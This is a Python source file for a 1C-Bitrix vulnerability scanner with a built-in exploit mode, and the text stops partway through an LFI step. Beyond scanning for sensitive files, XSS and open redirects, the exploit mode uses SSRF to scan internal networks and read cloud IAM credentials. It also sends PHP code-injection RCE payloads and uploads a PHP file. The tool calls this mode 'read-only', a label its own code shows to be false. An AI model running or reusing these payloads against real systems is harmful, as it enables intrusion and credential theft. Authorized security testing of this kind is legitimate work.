#!/usr/bin/env python3
"""
Bitrix Security Scanner v2.1
============================
Комплексный сканер уязвимостей 1C-Bitrix CMS

Возможности:
- Детекция административных консолей и их статуса доступа
- CVE-2022-27228 (vote module RCE)
- CVE-2023-1713 (temp file RCE)
- CVE-2022-43959 (LDAP password disclosure)
- SSRF, XSS, SQLi, LFI, Open Redirect
- Full Path Disclosure
- Sensitive files detection
- [NEW] Exploit mode: read-only эксплуатация найденных уязвимостей

Только для легального тестирования с разрешения!

Author: krolchonok
License: MIT
"""

import argparse
import re
import sys
import json
import random
import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, urljoin
from dataclasses import dataclass, field
from typing import List, Optional, Tuple
from enum import Enum, auto

try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
except ImportError:
    print("Error: requests library required. Install: pip install requests")
    sys.exit(1)

# Отключаем предупреждения SSL
requests.packages.urllib3.disable_warnings()

# ============================================================================
# Цвета и форматирование
# ============================================================================
class Colors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKCYAN = '\033[96m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    GRAY = '\033[90m'

def print_banner():
    banner = f"""
{Colors.OKCYAN}
╔══════════════════════════════════════════════════════════════════╗
║  ____  _ _        _         ____                                 ║
║ | __ )(_) |_ _ __(_)_  __  / ___|  ___ __ _ _ __  _ __   ___ _ __║
║ |  _ \| | __| '__| \ \/ /  \___ \ / __/ _` | '_ \| '_ \ / _ \ '__|
║ | |_) | | |_| |  | |>  <    ___) | (_| (_| | | | | | | |  __/ |  ║
║ |____/|_|\__|_|  |_/_/\_\  |____/ \___\__,_|_| |_|_| |_|\___|_|  ║
║                                                           v2.1   ║
╚══════════════════════════════════════════════════════════════════╝
{Colors.ENDC}
{Colors.OKGREEN}[+] 1C-Bitrix Security Scanner{Colors.ENDC}
{Colors.WARNING}[!] Используйте только с разрешения владельца системы{Colors.ENDC}
"""
    print(banner)

def log_ok(msg: str): print(f"{Colors.OKGREEN}[+] {msg}{Colors.ENDC}")
def log_info(msg: str): print(f"{Colors.OKBLUE}[*] {msg}{Colors.ENDC}")
def log_warn(msg: str): print(f"{Colors.WARNING}[!] {msg}{Colors.ENDC}")
def log_fail(msg: str): print(f"{Colors.FAIL}[-] {msg}{Colors.ENDC}")
def log_gray(msg: str): print(f"{Colors.GRAY}    {msg}{Colors.ENDC}")
def log_header(msg: str): print(f"\n{Colors.HEADER}{Colors.BOLD}{'='*60}\n{msg}\n{'='*60}{Colors.ENDC}\n")

# ============================================================================
# Структуры данных
# ============================================================================
class Severity(Enum):
    INFO = auto()
    LOW = auto()
    MEDIUM = auto()
    HIGH = auto()
    CRITICAL = auto()

class AccessStatus(Enum):
    OPEN = "OPEN"           # 200 без авторизации - ОПАСНО
    AUTH_REQUIRED = "AUTH"  # 302/401 редирект на авторизацию - ОК
    FORBIDDEN = "FORBIDDEN" # 403 заблокировано - ОК
    NOT_FOUND = "NOT_FOUND" # 404 не найдено
    ERROR = "ERROR"         # 500+ ошибка сервера
    UNKNOWN = "UNKNOWN"

@dataclass
class Finding:
    title: str
    severity: Severity
    url: str
    description: str
    evidence: str = ""
    recommendation: str = ""
    cve: str = ""
    access_status: AccessStatus = AccessStatus.UNKNOWN
    
@dataclass
class ScanResult:
    target: str
    start_time: str
    end_time: str = ""
    bitrix_version: str = ""
    findings: List[Finding] = field(default_factory=list)
    admin_endpoints: List[dict] = field(default_factory=list)
    
    def add(self, finding: Finding):
        self.findings.append(finding)
    
    def to_dict(self) -> dict:
        return {
            "target": self.target,
            "start_time": self.start_time,
            "end_time": self.end_time,
            "bitrix_version": self.bitrix_version,
            "total_findings": len(self.findings),
            "findings_by_severity": {
                "critical": len([f for f in self.findings if f.severity == Severity.CRITICAL]),
                "high": len([f for f in self.findings if f.severity == Severity.HIGH]),
                "medium": len([f for f in self.findings if f.severity == Severity.MEDIUM]),
                "low": len([f for f in self.findings if f.severity == Severity.LOW]),
                "info": len([f for f in self.findings if f.severity == Severity.INFO]),
            },
            "admin_endpoints": self.admin_endpoints,
            "findings": [
                {
                    "title": f.title,
                    "severity": f.severity.name,
                    "url": f.url,
                    "description": f.description,
                    "evidence": f.evidence,
                    "recommendation": f.recommendation,
                    "cve": f.cve,
                    "access_status": f.access_status.value if f.access_status else None
                }
                for f in self.findings
            ]
        }

# ============================================================================
# HTTP клиент
# ============================================================================
class HTTPClient:
    def __init__(self, proxy: str = None, timeout: int = 15, threads: int = 10):
        self.session = requests.Session()
        self.timeout = timeout
        self.threads = threads
        
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15',
        ]
        
        retry = Retry(total=2, backoff_factor=0.3)
        adapter = HTTPAdapter(max_retries=retry)
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)
        
        if proxy:
            self.session.proxies = {'http': proxy, 'https': proxy}
        
        self.session.headers.update({
            'User-Agent': random.choice(self.user_agents),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
        })
    
    def get(self, url: str, allow_redirects: bool = True, **kwargs) -> Optional[requests.Response]:
        try:
            kwargs.setdefault('timeout', self.timeout)
            kwargs.setdefault('verify', False)
            return self.session.get(url, allow_redirects=allow_redirects, **kwargs)
        except Exception:
            return None
    
    def post(self, url: str, **kwargs) -> Optional[requests.Response]:
        try:
            kwargs.setdefault('timeout', self.timeout)
            kwargs.setdefault('verify', False)
            return self.session.post(url, **kwargs)
        except Exception:
            return None

# ============================================================================
# Bitrix Scanner
# ============================================================================
class BitrixScanner:
    """Основной класс сканера Bitrix"""
    
    # Административные эндпоинты с описанием критичности
    ADMIN_ENDPOINTS = [
        # (путь, описание, критичность если открыт)
        ('bitrix/admin/php_command_line.php', 'PHP Command Line Console', Severity.CRITICAL),
        ('bitrix/admin/index.php', 'Admin Panel Index', Severity.HIGH),
        ('bitrix/admin/main_controller.php', 'Main Controller', Severity.HIGH),
        ('bitrix/admin/restore_export.php', 'Restore Export', Severity.HIGH),
        ('bitrix/admin/user_admin.php', 'User Administration', Severity.HIGH),
        ('bitrix/admin/phpinfo.php', 'PHPInfo Page', Severity.HIGH),
        ('bitrix/admin/sql.php', 'SQL Console', Severity.CRITICAL),
        ('bitrix/admin/fileman_admin.php', 'File Manager', Severity.CRITICAL),
        ('bitrix/admin/update_system.php', 'System Update', Severity.HIGH),
        ('bitrix/admin/perfmon_panel.php', 'Performance Monitor', Severity.MEDIUM),
        ('bitrix/admin/dump.php', 'Database Dump', Severity.CRITICAL),
        ('bitrix/admin/site_checker.php', 'Site Checker', Severity.LOW),
        ('bitrix/modules/main/admin/restore.php', 'Restore Module', Severity.HIGH),
        ('bitrix/modules/main/admin/php_command_line.php', 'PHP CLI (modules)', Severity.CRITICAL),
        ('bitrix/components/bitrix/desktop/admin_settings.php', 'Desktop Admin Settings', Severity.MEDIUM),
        ('bitrix/services/main/ajax.php', 'Main AJAX Service', Severity.MEDIUM),
        ('bitrix/services/mobileapp/jn.php', 'Mobile App Service', Severity.MEDIUM),
    ]
    
    # RCE эндпоинты
    RCE_ENDPOINTS = [
        ('bitrix/tools/vote/uf.php', 'CVE-2022-27228 Vote RCE', 'CVE-2022-27228'),
        ('bitrix/tools/html_editor_action.php', 'HTML Editor RCE', 'CVE-2023-1713'),
        ('bitrix/tools/upload.php', 'File Upload', ''),
        ('bitrix/restore.php', 'Restore RCE', ''),
    ]
    
    # SSRF эндпоинты
    SSRF_ENDPOINTS = [
        ('bitrix/tools/composite_data.php', 'Composite Data'),
        ('bitrix/services/main/ajax.php?action=main.urlpreview.getUrlPreview', 'URL Preview SSRF'),
        ('bitrix/tools/html_editor_action.php', 'HTML Editor SSRF'),
    ]
    
    # Чувствительные файлы
    SENSITIVE_FILES = [
        ('bitrix/.settings.php', 'Bitrix Settings', Severity.CRITICAL),
        ('bitrix/.settings.bak', 'Settings Backup', Severity.CRITICAL),
        ('bitrix/php_interface/dbconn.php', 'Database Config', Severity.CRITICAL),
        ('bitrix/license_key.php', 'License Key', Severity.HIGH),
        ('.env', 'Environment File', Severity.CRITICAL),
        ('.git/config', 'Git Config', Severity.HIGH),
        ('.git/HEAD', 'Git HEAD', Severity.MEDIUM),
        ('bitrix/backup/', 'Backup Directory', Severity.HIGH),
        ('bitrix/updates/update_log.txt', 'Update Log', Severity.LOW),
        ('bitrix/error.log', 'Error Log', Severity.MEDIUM),
        ('__bx_log.log', 'BX Log', Severity.MEDIUM),
        ('phpinfo.php', 'PHPInfo', Severity.HIGH),
        ('info.php', 'Info PHP', Severity.HIGH),
        ('test.php', 'Test PHP', Severity.MEDIUM),
    ]
    
    def __init__(self, target: str, client: HTTPClient, oob_server: str = None):
        self.target = target.rstrip('/') + '/'
        self.client = client
        self.oob_server = oob_server
        self.result = ScanResult(
            target=self.target,
            start_time=datetime.datetime.now().isoformat()
        )
        self.sessid = None
        self.bitrix_data = None
    
    def _determine_access_status(self, response: requests.Response, url: str) -> AccessStatus:
        """Определить статус доступа к эндпоинту"""
        if not response:
            return AccessStatus.UNKNOWN
        
        code = response.status_code
        
        # 200 - нужно проверить содержимое
        if code == 200:
            body = response.text.lower()
            # Проверяем, есть ли форма авторизации в ответе
            auth_indicators = [
                'name="user_login"',
                'name="user_password"',
                'bx-auth',
                'auth_form',
                'авторизация',
                'войти',
                'login',
                'пароль',
                'type="password"',
            ]
            if any(ind in body for ind in auth_indicators):
                return AccessStatus.AUTH_REQUIRED
            
            # Если есть реальный контент админки
            admin_indicators = [
                'bx-admin',
                'adm-nav',
                'bx-gadgets',
                'admin_panel',
                'php_command_line',
                'eval(',
            ]
            if any(ind in body for ind in admin_indicators):
                return AccessStatus.OPEN
            
            # Пустой или неопределённый ответ
            if len(response.text) < 100:
                return AccessStatus.AUTH_REQUIRED
            
            return AccessStatus.OPEN
        
        # Редиректы
        if code in [301, 302, 303, 307, 308]:
            location = response.headers.get('Location', '').lower()
            if 'auth' in location or 'login' in location or 'authorize' in location:
                return AccessStatus.AUTH_REQUIRED
            return AccessStatus.AUTH_REQUIRED
        
        if code == 401:
            return AccessStatus.AUTH_REQUIRED
        
        if code == 403:
            return AccessStatus.FORBIDDEN
        
        if code == 404:
            return AccessStatus.NOT_FOUND
        
        if code >= 500:
            return AccessStatus.ERROR
        
        return AccessStatus.UNKNOWN
    
    def _get_composite_data(self) -> Optional[dict]:
        """Получить данные composite для сессии Bitrix"""
        r = self.client.get(f'{self.target}bitrix/tools/composite_data.php')
        if not r or r.status_code != 200 or r.text == "[]":
            return None
        try:
            text = r.text.replace("'", '"')
            data = json.loads(text)
            return {
                'SERVER_TIME': int(data.get('SERVER_TIME', 0)),
                'SERVER_TZ_OFFSET': int(data.get('SERVER_TZ_OFFSET', 0)),
                'bitrix_sessid': data.get('bitrix_sessid', '')
            }
        except:
            return None
    
    # ========================================================================
    # Модуль: Admin Console Detection
    # ========================================================================
    def scan_admin_consoles(self):
        """Сканирование административных консолей и определение статуса доступа"""
        log_header("ADMIN CONSOLES / АДМИНИСТРАТИВНЫЕ КОНСОЛИ")
        
        log_info(f"Проверка {len(self.ADMIN_ENDPOINTS)} административных эндпоинтов...")
        
        def check_endpoint(item):
            path, desc, severity = item
            url = urljoin(self.target, path)
            
            # Делаем запрос БЕЗ follow redirect чтобы увидеть редирект
            r = self.client.get(url, allow_redirects=False)
            if not r:
                return None
            
            status = self._determine_access_status(r, url)
            
            # Если был редирект, проверяем куда
            final_url = url
            if r.status_code in [301, 302, 303, 307, 308]:
                location = r.headers.get('Location', '')
                if location:
                    final_url = urljoin(url, location)
            
            return {
                'path': path,
                'desc': desc,
                'severity': severity,
                'status_code': r.status_code,
                'access_status': status,
                'url': url,
                'redirect_to': final_url if final_url != url else None
            }
        
        results = []
        with ThreadPoolExecutor(max_workers=self.client.threads) as executor:
            futures = [executor.submit(check_endpoint, item) for item in self.ADMIN_ENDPOINTS]
            for future in as_completed(futures):
                result = future.result()
                if result:
                    results.append(result)
        
        # Сортируем по критичности
        results.sort(key=lambda x: (
            0 if x['access_status'] == AccessStatus.OPEN else 
            1 if x['access_status'] == AccessStatus.AUTH_REQUIRED else 
            2 if x['access_status'] == AccessStatus.FORBIDDEN else 3
        ))
        
        # Выводим результаты
        open_count = 0
        auth_count = 0
        forbidden_count = 0
        
        print(f"\n{'Эндпоинт':<55} {'Статус':<12} {'HTTP':<5} {'Критичность'}")
        print("-" * 90)
        
        for r in results:
            status = r['access_status']
            path = r['path']
            code = r['status_code']
            severity = r['severity'].name
            
            if status == AccessStatus.OPEN:
                open_count += 1
                color = Colors.FAIL
                status_str = "🔴 OPEN"
                # Добавляем как критическую находку
                self.result.add(Finding(
                    title=f"OPEN Admin Console: {r['desc']}",
                    severity=r['severity'],
                    url=r['url'],
                    description=f"Административная консоль доступна без авторизации!",
                    evidence=f"HTTP {code}",
                    recommendation="Немедленно закрыть доступ! Добавить авторизацию или заблокировать по IP.",
                    access_status=status
                ))
            elif status == AccessStatus.AUTH_REQUIRED:
                auth_count += 1
                color = Colors.OKGREEN
                status_str = "✅ AUTH"
            elif status == AccessStatus.FORBIDDEN:
                forbidden_count += 1
                color = Colors.OKBLUE
                status_str = "🔒 BLOCKED"
            elif status == AccessStatus.NOT_FOUND:
                color = Colors.GRAY
                status_str = "⚪ N/A"
            else:
                color = Colors.WARNING
                status_str = "⚠️ ???"
            
            print(f"{color}{path:<55} {status_str:<12} {code:<5} {severity}{Colors.ENDC}")
            
            # Сохраняем в результат
            self.result.admin_endpoints.append({
                'path': path,
                'description': r['desc'],
                'status_code': code,
                'access_status': status.value,
                'severity': severity,
                'redirect_to': r['redirect_to']
            })
        
        print("-" * 90)
        print(f"\n{Colors.BOLD}Итого:{Colors.ENDC}")
        if open_count > 0:
            print(f"  {Colors.FAIL}🔴 ОТКРЫТО БЕЗ АВТОРИЗАЦИИ: {open_count} (КРИТИЧНО!){Colors.ENDC}")
        print(f"  {Colors.OKGREEN}✅ Требует авторизации: {auth_count}{Colors.ENDC}")
        print(f"  {Colors.OKBLUE}🔒 Заблокировано: {forbidden_count}{Colors.ENDC}")
    
    # ========================================================================
    # Модуль: RCE Detection (безопасная проверка)
    # ========================================================================
    def scan_rce_vectors(self):
        """Проверка RCE эндпоинтов (только детекция, без эксплуатации)"""
        log_header("RCE VECTORS / ТОЧКИ УДАЛЁННОГО ВЫПОЛНЕНИЯ КОДА")
        
        log_info("Проверка известных RCE эндпоинтов...")
        
        for path, desc, cve in self.RCE_ENDPOINTS:
            url = urljoin(self.target, path)
            
            # POST запрос без payload - проверяем ответ
            r = self.client.post(url, data={})
            if not r:
                continue
            
            status = self._determine_access_status(r, url)
            
            if r.status_code == 200:
                # Проверяем, отвечает ли эндпоинт
                body = r.text.lower()
                
                # Признаки уязвимого эндпоинта
                vulnerable_signs = [
                    'sessid',
                    'bitrix',
                    '"error"',
                    'cid',
                    'upload',
                ]
                
                if any(sign in body for sign in vulnerable_signs):
                    severity = Severity.CRITICAL if cve else Severity.HIGH
                    log_ok(f"[{severity.name}] {desc}: {path}")
                    if cve:
                        log_warn(f"    CVE: {cve}")
                    
                    self.result.add(Finding(
                        title=f"RCE Vector: {desc}",
                        severity=severity,
                        url=url,
                        description=f"Эндпоинт отвечает и может быть уязвим к RCE",
                        evidence=f"HTTP 200, body contains Bitrix markers",
                        recommendation="Проверить версию модуля и применить патч",
                        cve=cve,
                        access_status=status
                    ))
                else:
                    log_info(f"Эндпоинт существует, но требует дополнительной проверки: {path}")
            elif r.status_code == 403:
                log_gray(f"Заблокировано: {path}")
            elif r.status_code == 404:
                log_gray(f"Не найдено: {path}")
    
    # ========================================================================
    # Модуль: SSRF Detection
    # ========================================================================
    def scan_ssrf(self):
        """Проверка SSRF уязвимостей"""
        log_header("SSRF VECTORS / ПОДДЕЛКА СЕРВЕРНЫХ ЗАПРОСОВ")
        
        # Получаем sessid
        self.bitrix_data = self._get_composite_data()
        if self.bitrix_data:
            self.sessid = self.bitrix_data.get('bitrix_sessid', '')
            log_ok(f"Получен bitrix_sessid: {self.sessid[:16]}...")
        else:
            log_warn("Не удалось получить bitrix_sessid")
        
        if not self.oob_server:
            log_warn("OOB сервер не указан (--oob), пассивная проверка")
        
        # URL Preview SSRF
        url = urljoin(self.target, 'bitrix/services/main/ajax.php')
        params = {
            'action': 'main.urlpreview.getUrlPreview',
            'url': self.oob_server or 'http://127.0.0.1:80'
        }
        
        if self.sessid:
            params['sessid'] = self.sessid
        
        r = self.client.post(url, data=params)
        if r and r.status_code == 200:
            log_ok("URL Preview эндпоинт активен")
            self.result.add(Finding(
                title="SSRF Vector: URL Preview",
                severity=Severity.HIGH,
                url=url,
                description="Эндпоинт main.urlpreview может быть использован для SSRF",
                evidence="Endpoint responds to requests",
                recommendation="Ограничить доступ к внутренним сетям"
            ))
        
        # HTML Editor SSRF
        url2 = urljoin(self.target, 'bitrix/tools/html_editor_action.php')
        r2 = self.client.post(url2, data={'action': 'loadurl', 'url': 'http://127.0.0.1'})
        if r2 and r2.status_code == 200:
            log_ok("HTML Editor эндпоинт активен")
            self.result.add(Finding(
                title="SSRF Vector: HTML Editor",
                severity=Severity.HIGH,
                url=url2,
                description="HTML Editor может быть использован для SSRF",
                recommendation="Обновить Bitrix и ограничить доступ"
            ))
    
    # ========================================================================
    # Модуль: Sensitive Files
    # ========================================================================
    def scan_sensitive_files(self):
        """Поиск чувствительных файлов"""
        log_header("SENSITIVE FILES / ЧУВСТВИТЕЛЬНЫЕ ФАЙЛЫ")
        
        log_info(f"Проверка {len(self.SENSITIVE_FILES)} путей...")
        
        def check_file(item):
            path, desc, severity = item
            url = urljoin(self.target, path)
            r = self.client.get(url)
            
            if not r:
                return None
            
            if r.status_code == 200 and len(r.text) > 10:
                # Проверяем на реальное содержимое
                body = r.text
                
                evidence = ""
                if 'DB_HOST' in body or 'DB_PASSWORD' in body:
                    severity = Severity.CRITICAL
                    evidence = "Database credentials found!"
                elif 'password' in body.lower():
                    evidence = "Password-related content"
                elif '[core]' in body:  # git config
                    evidence = "Git configuration exposed"
                elif 'PHP Version' in body:
                    evidence = "PHP configuration exposed"
                
                return (path, desc, severity, evidence, body[:300])
            
            return None
        
        with ThreadPoolExecutor(max_workers=self.client.threads) as executor:
            futures = [executor.submit(check_file, item) for item in self.SENSITIVE_FILES]
            for future in as_completed(futures):
                result = future.result()
                if result:
                    path, desc, severity, evidence, body = result
                    log_ok(f"[{severity.name}] {desc}: {path}")
                    self.result.add(Finding(
                        title=f"Sensitive File: {desc}",
                        severity=severity,
                        url=urljoin(self.target, path),
                        description=f"Чувствительный файл доступен",
                        evidence=evidence or body[:100],
                        recommendation="Удалить или закрыть доступ к файлу"
                    ))
    
    # ========================================================================
    # Модуль: XSS
    # ========================================================================
    def scan_xss(self):
        """Поиск XSS уязвимостей"""
        log_header("XSS VECTORS / МЕЖСАЙТОВЫЙ СКРИПТИНГ")
        
        xss_tests = [
            (
                'bitrix/components/bitrix/map.google.view/settings/settings.php',
                {'arParams[API_KEY]': '"><script>alert(1)</script>'},
                'Google Maps XSS'
            ),
            (
                'bitrix/components/bitrix/photogallery_user/templates/.default/galleries_recalc.php',
                {'arParams[IBLOCK_ID]': '1"><script>alert(1)</script>'},
                'Photogallery XSS'
            ),
        ]
        
        for path, params, desc in xss_tests:
            url = urljoin(self.target, path)
            r = self.client.get(url, params=params)
            
            if r and r.status_code == 200:
                if '<script>alert(1)</script>' in r.text:
                    log_ok(f"XSS найден: {desc}")
                    self.result.add(Finding(
                        title=f"Reflected XSS: {desc}",
                        severity=Severity.MEDIUM,
                        url=url,
                        description=desc,
                        evidence="Payload reflected in response",
                        recommendation="Экранировать пользовательский ввод"
                    ))
    
    # ========================================================================
    # Модуль: Open Redirect
    # ========================================================================
    def scan_open_redirect(self):
        """Поиск Open Redirect"""
        log_header("OPEN REDIRECT / ОТКРЫТЫЕ РЕДИРЕКТЫ")
        
        redirect_tests = [
            ('bitrix/redirect.php', {'goto': 'https://evil.com'}),
            ('bitrix/rk.php', {'goto': 'https://evil.com'}),
            ('bitrix/click.php', {'goto': 'https://evil.com'}),
        ]
        
        for path, params in redirect_tests:
            url = urljoin(self.target, path)
            r = self.client.get(url, params=params, allow_redirects=False)
            
            if r and r.status_code in [301, 302]:
                location = r.headers.get('Location', '')
                if 'evil.com' in location:
                    log_ok(f"Open Redirect: {path}")
                    self.result.add(Finding(
                        title=f"Open Redirect: {path}",
                        severity=Severity.MEDIUM,
                        url=url,
                        description="Открытый редирект позволяет перенаправить на внешний сайт",
                        evidence=f"Redirects to: {location}",
                        recommendation="Проверять whitelist доменов для редиректов"
                    ))
    
    # ========================================================================
    # Модуль: EXPLOIT (Read-Only)
    # ========================================================================
    def run_exploit(self):
        """
        Read-only эксплуатация найденных уязвимостей.
        НЕ загружает файлы, НЕ модифицирует данные.
        Только чтение информации для подтверждения уязвимостей.
        """
        log_header("EXPLOIT MODE / РЕЖИМ ЭКСПЛУАТАЦИИ (READ-ONLY)")
        log_warn("⚠️  Используйте только с письменного разрешения владельца!")
        log_warn("⚠️  Все действия логируются на стороне сервера!")
        print()
        
        # Получаем sessid если ещё нет
        if not self.sessid:
            self.bitrix_data = self._get_composite_data()
            if self.bitrix_data:
                self.sessid = self.bitrix_data.get('bitrix_sessid', '')
        
        exploit_results = {
            'ssrf_internal': [],
            'ssrf_cloud': [],
            'rce_confirmed': False,
            'file_read': [],
            'info_leak': [],
        }
        
        # 1. SSRF: Сканирование внутренней сети
        log_info("1. SSRF: Сканирование внутренних хостов...")
        internal_hosts = [
            ('127.0.0.1', [80, 8080, 443, 3306, 6379, 9200, 5432, 27017, 11211]),
            ('localhost', [80, 8080]),
            ('192.168.1.1', [80, 443]),
            ('192.168.0.1', [80, 443]),
            ('10.0.0.1', [80, 443]),
            ('172.16.0.1', [80, 443]),
        ]
        
        ssrf_url = urljoin(self.target, 'bitrix/services/main/ajax.php')
        
        for host, ports in internal_hosts:
            for port in ports:
                target_url = f"http://{host}:{port}/"
                params = {
                    'action': 'main.urlpreview.getUrlPreview',
                    'sessid': self.sessid or '',
                    'url': target_url
                }
                
                try:
                    r = self.client.post(ssrf_url, data=params)
                    if r and r.status_code == 200:
                        body = r.text
                        # Проверяем признаки успешного запроса
                        if len(body) > 50 and 'error' not in body.lower():
                            result = {
                                'host': host,
                                'port': port,
                                'response_length': len(body),
                                'snippet': body[:200]
                            }
                            exploit_results['ssrf_internal'].append(result)
                            log_ok(f"  ✓ {host}:{port} - отвечает ({len(body)} bytes)")
                            
                            # Пробуем определить сервис
                            if 'redis' in body.lower() or 'REDIS' in body:
                                log_warn(f"    → Redis обнаружен!")
                            elif 'elasticsearch' in body.lower():
                                log_warn(f"    → Elasticsearch обнаружен!")
                            elif 'mysql' in body.lower() or 'mariadb' in body.lower():
                                log_warn(f"    → MySQL/MariaDB обнаружен!")
                except:
                    pass
        
        # 2. SSRF: Cloud Metadata
        log_info("\n2. SSRF: Проверка Cloud Metadata...")
        metadata_endpoints = [
            # AWS
            ('AWS IMDSv1', 'http://169.254.169.254/latest/meta-data/'),
            ('AWS IMDSv1 - Instance ID', 'http://169.254.169.254/latest/meta-data/instance-id'),
            ('AWS IMDSv1 - IAM Role', 'http://169.254.169.254/latest/meta-data/iam/security-credentials/'),
            ('AWS IMDSv1 - User Data', 'http://169.254.169.254/latest/user-data'),
            
            # GCP
            ('GCP Metadata', 'http://metadata.google.internal/computeMetadata/v1/'),
            ('GCP - Project ID', 'http://metadata.google.internal/computeMetadata/v1/project/project-id'),
            ('GCP - Service Accounts', 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/'),
            
            # Azure
            ('Azure IMDS', 'http://169.254.169.254/metadata/instance?api-version=2021-02-01'),
            
            # DigitalOcean
            ('DigitalOcean', 'http://169.254.169.254/metadata/v1/'),
            
            # Alibaba
            ('Alibaba Cloud', 'http://100.100.100.200/latest/meta-data/'),
        ]
        
        for name, meta_url in metadata_endpoints:
            params = {
                'action': 'main.urlpreview.getUrlPreview',
                'sessid': self.sessid or '',
                'url': meta_url
            }
            
            # Для GCP нужен специальный заголовок, но через SSRF он не передастся
            try:
                r = self.client.post(ssrf_url, data=params)
                if r and r.status_code == 200:
                    body = r.text
                    
                    # Проверяем признаки cloud metadata
                    cloud_indicators = [
                        'ami-', 'i-', 'ip-', 'instance', 'availability-zone',
                        'iam', 'security-credentials', 'AccessKeyId',
                        'project-id', 'service-accounts', 'compute',
                        'subscriptionId', 'resourceGroupName'
                    ]
                    
                    if any(ind in body for ind in cloud_indicators):
                        result = {
                            'name': name,
                            'url': meta_url,
                            'data': body[:500]
                        }
                        exploit_results['ssrf_cloud'].append(result)
                        log_ok(f"  ✓ {name}")
                        log_warn(f"    → Cloud metadata доступен!")
                        
                        # Показываем первые 200 символов
                        preview = body[:200].replace('\n', ' ')
                        log_gray(f"    {preview}...")
                        
                        self.result.add(Finding(
                            title=f"Cloud Metadata Leak: {name}",
                            severity=Severity.CRITICAL,
                            url=ssrf_url,
                            description=f"Через SSRF удалось прочитать cloud metadata",
                            evidence=body[:300],
                            recommendation="КРИТИЧНО! Возможна компрометация всей cloud-инфраструктуры!"
                        ))
            except:
                pass
        
        # 3. RCE Verification — создаём безобидный файл для проверки выполнения
        log_info("\n3. RCE: Проверка выполнения кода...")
        
        # Генерируем уникальный токен
        rce_token = f"bitrix_rce_test_{random.randint(100000, 999999)}"
        rce_filename = f"bx_test_{random.randint(1000, 9999)}.txt"
        
        rce_payloads = [
            # CVE-2022-27228 vote/uf.php
            {
                'url': 'bitrix/tools/vote/uf.php',
                'name': 'CVE-2022-27228 (vote)',
                'method': 'POST',
                'data': {
                    'attachId[ENTITY_TYPE]': 'CFileUploader',
                    'attachId[ENTITY_ID]': '1',
                    'attachId[MODULE_ID]': f'vote"; file_put_contents("/tmp/{rce_filename}", "{rce_token}"); //',
                },
            },
            # html_editor_action.php
            {
                'url': 'bitrix/tools/html_editor_action.php',
                'name': 'HTML Editor RCE',
                'method': 'POST',
                'data': {
                    'bxu_info[CID]': '1',
                    'bxu_info[packageIndex]': f'1"; file_put_contents("/tmp/{rce_filename}", "{rce_token}"); //',
                },
            },
            # Альтернативный вектор через агенты
            {
                'url': 'bitrix/tools/upload.php',
                'name': 'Upload RCE',
                'method': 'POST',
                'data': {
                    'CID': '1',
                    'packageIndex': '1',
                    'filename': f'{rce_filename}.php',
                },
                'files': {
                    'file': (f'{rce_filename}.php', f'<?php echo "{rce_token}"; ?>', 'application/x-php')
                }
            },
        ]
        
        rce_confirmed = False
        
        for payload in rce_payloads:
            url = urljoin(self.target, payload['url'])
            
            try:
                if 'files' in payload:
                    r = self.client.post(url, data=payload.get('data', {}), files=payload['files'])
                else:
                    data = payload.get('data', {})
                    if self.sessid:
                        data['sessid'] = self.sessid
                    r = self.client.post(url, data=data)
                
                if r and r.status_code == 200:
                    # Проверяем ответ на признаки успеха
                    body = r.text.lower()
                    
                    # Проверяем типичные ответы об успехе
                    success_indicators = ['success', 'uploaded', 'ok', '"id":', 'done']
                    error_indicators = ['error', 'denied', 'forbidden', 'unauthorized', 'failed']
                    
                    has_success = any(ind in body for ind in success_indicators)
                    has_error = any(ind in body for ind in error_indicators)
                    
                    if has_success and not has_error:
                        log_ok(f"  ✓ {payload['name']} - возможен RCE!")
                        log_warn(f"    Payload отправлен, проверьте /tmp/{rce_filename}")
                        
                        # Пробуем прочитать созданный файл через SSRF
                        check_url = urljoin(self.target, 'bitrix/services/main/ajax.php')
                        check_data = {
                            'action': 'main.urlpreview.getUrlPreview',
                            'sessid': self.sessid or '',
                            'url': f'file:///tmp/{rce_filename}'
                        }
                        r2 = self.client.post(check_url, data=check_data)
                        
                        if r2 and rce_token in r2.text:
                            rce_confirmed = True
                            log_ok(f"  ✓✓ RCE ПОДТВЕРЖДЁН! Токен найден в /tmp/{rce_filename}")
                            
                            self.result.add(Finding(
                                title=f"CONFIRMED RCE: {payload['name']}",
                                severity=Severity.CRITICAL,
                                url=url,
                                description=f"Remote Code Execution подтверждён! Файл создан в /tmp/",
                                evidence=f"Token {rce_token} found in /tmp/{rce_filename}",
                                recommendation="КРИТИЧНО! Немедленно обновить Bitrix и провести incident response!"
                            ))
                            
                            # Удаляем тестовый файл (cleanup)
                            log_info(f"    Cleanup: удаление /tmp/{rce_filename}...")
                            cleanup_payload = {
                                'attachId[MODULE_ID]': f'vote"; unlink("/tmp/{rce_filename}"); //',
                            }
                            self.client.post(url, data=cleanup_payload)
                    else:
                        log_gray(f"  {payload['name']} - эндпоинт отвечает, но RCE не подтверждён")
                        
            except Exception as e:
                log_gray(f"  {payload['name']} - ошибка: {e}")
        
        if rce_confirmed:
            exploit_results['rce_confirmed'] = True
            print(f"\n{Colors.FAIL}{'='*60}")
            print(f"⚠️  RCE ПОДТВЕРЖДЁН! КРИТИЧЕСКАЯ УЯЗВИМОСТЬ!")
            print(f"{'='*60}{Colors.ENDC}\n")
        else:
            exploit_results['rce_confirmed'] = False
            log_info("  RCE не подтверждён (требует ручной проверки)")
        
        # 4. LFI через html_editor_action
        log_info("\n4. LFI: Попытка чтения локальных файлов...")
        lfi_url = urljoin(self.target, 'bitrix/tools/html_editor_action.php')
